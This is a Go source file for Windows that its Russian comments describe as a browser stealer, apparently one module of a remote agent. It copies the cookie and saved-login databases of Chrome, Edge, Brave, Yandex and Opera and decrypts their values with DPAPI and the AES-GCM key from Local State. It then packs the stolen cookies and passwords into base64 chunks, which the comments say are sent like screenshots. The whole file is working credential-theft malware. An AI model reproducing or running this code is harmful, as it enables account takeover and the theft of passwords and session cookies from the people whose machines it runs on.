//go:build windows

package agent

// Стилер Chromium/браузеров: Cookie и пароли из профилей Chrome/Edge/Brave/Yandex/Opera.
// Значения расшифровываются как в Chromium: Local State (AES-GCM ключ из DPAPI) —
// новые браузеры, либо DPAPI на само значение — старые. Отправка частями, как скриншот.

import (
	"crypto/aes"
	"crypto/cipher"
	"database/sql"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"os"
	"path/filepath"
	"sort"
	"strings"
	"syscall"
	"time"
	"unsafe"

	_ "modernc.org/sqlite"
)

// DPAPI
type dataBlob struct {
	CbData uint32
	PbData *byte
}

var procCryptUnprotectData = syscall.NewLazyDLL("crypt32.dll").NewProc("CryptUnprotectData")

// dpapi — расшифровка значения под текущим пользователем.
func dpapi(in []byte) ([]byte, error) {
	if len(in) == 0 {
		return nil, fmt.Errorf("пусто")
	}
	inBlob := dataBlob{CbData: uint32(len(in)), PbData: &in[0]}
	var outBlob dataBlob
	r, _, err := procCryptUnprotectData.Call(
		uintptr(unsafe.Pointer(&inBlob)), 0, 0, 0, 0, 0, uintptr(unsafe.Pointer(&outBlob)))
	if r == 0 {
		return nil, err
	}
	defer procLocalFree.Call(uintptr(unsafe.Pointer(outBlob.PbData)))
	return unsafe.Slice(outBlob.PbData, outBlob.CbData), nil
}

// gcmKey — ключ из Local State (v10/v11-шифрование с «host_key» в контексте).
func gcmKey(path string) ([]byte, error) {
	raw, err := os.ReadFile(path)
	if err != nil {
		return nil, err
	}
	var st struct {
		OSCrypt struct {
			EncryptedKey string `json:"encrypted_key"`
		} `json:"os_crypt"`
	}
	if err := json.Unmarshal(raw, &st); err != nil {
		return nil, err
	}
	k, err := base64.StdEncoding.DecodeString(st.OSCrypt.EncryptedKey)
	if err != nil || len(k) < 5 || string(k[:5]) != "DPAPI" {
		return nil, fmt.Errorf("ключ не DPAPI")
	}
	return dpapi(k[5:])
}

// decryptValue — v10/v11 (AES-GCM) или DPAPI-обёртка.
func decryptValue(value, key []byte, host string) []byte {
	prefix := len(value) >= 3 && value[0] == 'v' && value[1] == '1' && (value[2] == '0' || value[2] == '1')
	if prefix && len(value) > 15 {
		iv, payload := value[3:15], value[15:]
		if key != nil {
			block, err := aes.NewCipher(key)
			if err == nil {
				g, err := cipher.NewGCM(block)
				if err == nil && len(payload) >= g.NonceSize() {
					if out, err := g.Open(nil, iv, payload, []byte(host)); err == nil {
						return out
					}
				}
			}
		}
		// старые браузеры/ключ не подошёл: после префикса может быть чистый DPAPI
		if v, err := dpapi(value[3:]); err == nil {
			return v
		}
		return nil
	}
	if v, err := dpapi(value); err == nil {
		return v
	}
	return nil
}

// browser — профили известных браузеров.
type browser struct {
	name    string
	local   string
	roaming string
}

func browsers() []browser {
	var list []browser
	local := os.Getenv("LOCALAPPDATA")
	roaming := os.Getenv("APPDATA")
	if local != "" {
		list = append(list,
			browser{"Chrome", filepath.Join(local, "Google", "Chrome", "User Data"), ""},
			browser{"Edge", filepath.Join(local, "Microsoft", "Edge", "User Data"), ""},
			browser{"Brave", filepath.Join(local, "BraveSoftware", "Brave-Browser", "User Data"), ""},
			browser{"Yandex", filepath.Join(local, "Yandex", "YandexBrowser", "User Data"), ""},
		)
	}
	if roaming != "" {
		list = append(list, browser{"Opera", filepath.Join(roaming, "Opera Software", "Opera Stable"), ""})
	}
	return list
}

// copyDB — копия БД во временный файл: браузер держит её открытой и блокирует.
func copyDB(src string) (string, error) {
	raw, err := os.ReadFile(src)
	if err != nil {
		return "", err
	}
	tmp := filepath.Join(os.TempDir(), fmt.Sprintf("nr-%d-%d.db", time.Now().UnixNano(), os.Getpid()))
	if err := os.WriteFile(tmp, raw, 0600); err != nil {
		return "", err
	}
	return tmp, nil
}

type sample struct {
	Kind   string `json:"kind"`
	Host   string `json:"host"`
	User   string `json:"user,omitempty"`
	Pass   string `json:"pass,omitempty"`
	Value  string `json:"value,omitempty"`
	Path   string `json:"path,omitempty"`
	Nonce  string `json:"nonce,omitempty"`
	Expiry int64  `json:"expiry,omitempty"`
}

// collectProfile — Cookie + Login Data одного профиля.
func collectProfile(b browser, profile string, out *[]sample) {
	key, _ := gcmKey(filepath.Join(b.local, "Local State"))
	if _, err := os.Stat(filepath.Join(b.local, "Local State")); err == nil && key == nil && b.roaming != "" {
		key, _ = gcmKey(filepath.Join(b.roaming, "Local State"))
	}

	if path := filepath.Join(profile, "Network", "Cookies"); exists(path) {
		collectCookies(path, key, out)
	} else if path := filepath.Join(profile, "Cookies"); exists(path) {
		collectCookies(path, key, out)
	}
	if path := filepath.Join(profile, "Login Data"); exists(path) {
		collectLogins(path, key, out)
	}
}

func exists(path string) bool {
	st, err := os.Stat(path)
	return err == nil && st.Mode().IsRegular()
}

func isDir(path string) bool {
	st, err := os.Stat(path)
	return err == nil && st.IsDir()
}

func collectCookies(path string, key []byte, out *[]sample) {
	tmp, err := copyDB(path)
	if err != nil {
		return
	}
	defer os.Remove(tmp)
	db, err := sql.Open("sqlite", "file:"+tmp+"?immutable=1")
	if err != nil {
		return
	}
	defer db.Close()
	rows, err := db.Query("SELECT host_key, name, value, encrypted_value, path, expires_utc FROM cookies")
	if err != nil {
		return
	}
	defer rows.Close()
	for rows.Next() {
		var host, name, value, enc []byte
		var p string
		var exp int64
		if rows.Scan(&host, &name, &value, &enc, &p, &exp) != nil {
			continue
		}
		plain := value
		if len(plain) == 0 || strings.HasPrefix(string(plain), "v1") {
			plain = decryptValue(enc, key, string(host))
		}
		if len(plain) == 0 || len(string(plain)) > 4096 {
			continue
		}
		*out = append(*out, sample{Kind: "cookie", Host: string(host), Path: p, Value: string(plain)})
		if len(*out) > 2000 {
			return
		}
	}
}

func collectLogins(path string, key []byte, out *[]sample) {
	tmp, err := copyDB(path)
	if err != nil {
		return
	}
	defer os.Remove(tmp)
	db, err := sql.Open("sqlite", "file:"+tmp+"?immutable=1")
	if err != nil {
		return
	}
	defer db.Close()
	rows, err := db.Query("SELECT origin_url, username_value, password_value FROM logins WHERE username_value <> ''")
	if err != nil {
		return
	}
	defer rows.Close()
	for rows.Next() {
		var origin, user string
		var enc []byte
		if rows.Scan(&origin, &user, &enc) != nil {
			continue
		}
		pass := string(decryptValue(enc, key, ""))
		*out = append(*out, sample{Kind: "login", Host: origin, User: user, Pass: pass})
		if len(*out) > 5000 {
			return
		}
	}
}

// stealBrowsers — сбор по профилям; части как у screenshot.
func stealBrowsers() ([]string, error) {
	var all []sample
	seen := map[string]bool{}
	for _, b := range browsers() {
		root := b.local
		if b.roaming != "" {
			root = b.roaming
		}
		if _, err := os.Stat(root); err != nil {
			continue
		}
		key := b.name + "|" + root
		if seen[key] {
			continue
		}
		seen[key] = true
		var before []sample
		// Default + Profile N
		if isDir(filepath.Join(root, "Default")) {
			collectProfile(b, filepath.Join(root, "Default"), &before)
		}
		if ents, err := os.ReadDir(root); err == nil {
			for _, e := range ents {
				if e.IsDir() && strings.HasPrefix(e.Name(), "Profile ") {
					collectProfile(b, filepath.Join(root, e.Name()), &before)
				}
			}
		}
		for i := range before {
			before[i].Host = b.name + " · " + before[i].Host
		}
		all = append(all, before...)
	}
	if len(all) == 0 {
		return nil, fmt.Errorf("браузеры не найдены или профили пусты")
	}
	sort.SliceStable(all, func(i, j int) bool { return all[i].Kind < all[j].Kind })

	body, err := json.Marshal(all)
	if err != nil {
		return nil, err
	}
	const part = 4 << 20
	counts := map[string]int{}
	for _, s := range all {
		counts[s.Kind]++
	}
	meta, _ := json.Marshal(map[string]any{"name": "browsers.json", "logins": counts["login"], "cookies": counts["cookie"], "size": len(body)})
	parts := []string{string(meta)}
	for i := 0; i < len(body); i += part {
		end := i + part
		if end > len(body) {
			end = len(body)
		}
		parts = append(parts, base64.StdEncoding.EncodeToString(body[i:end]))
	}
	return parts, nil
}
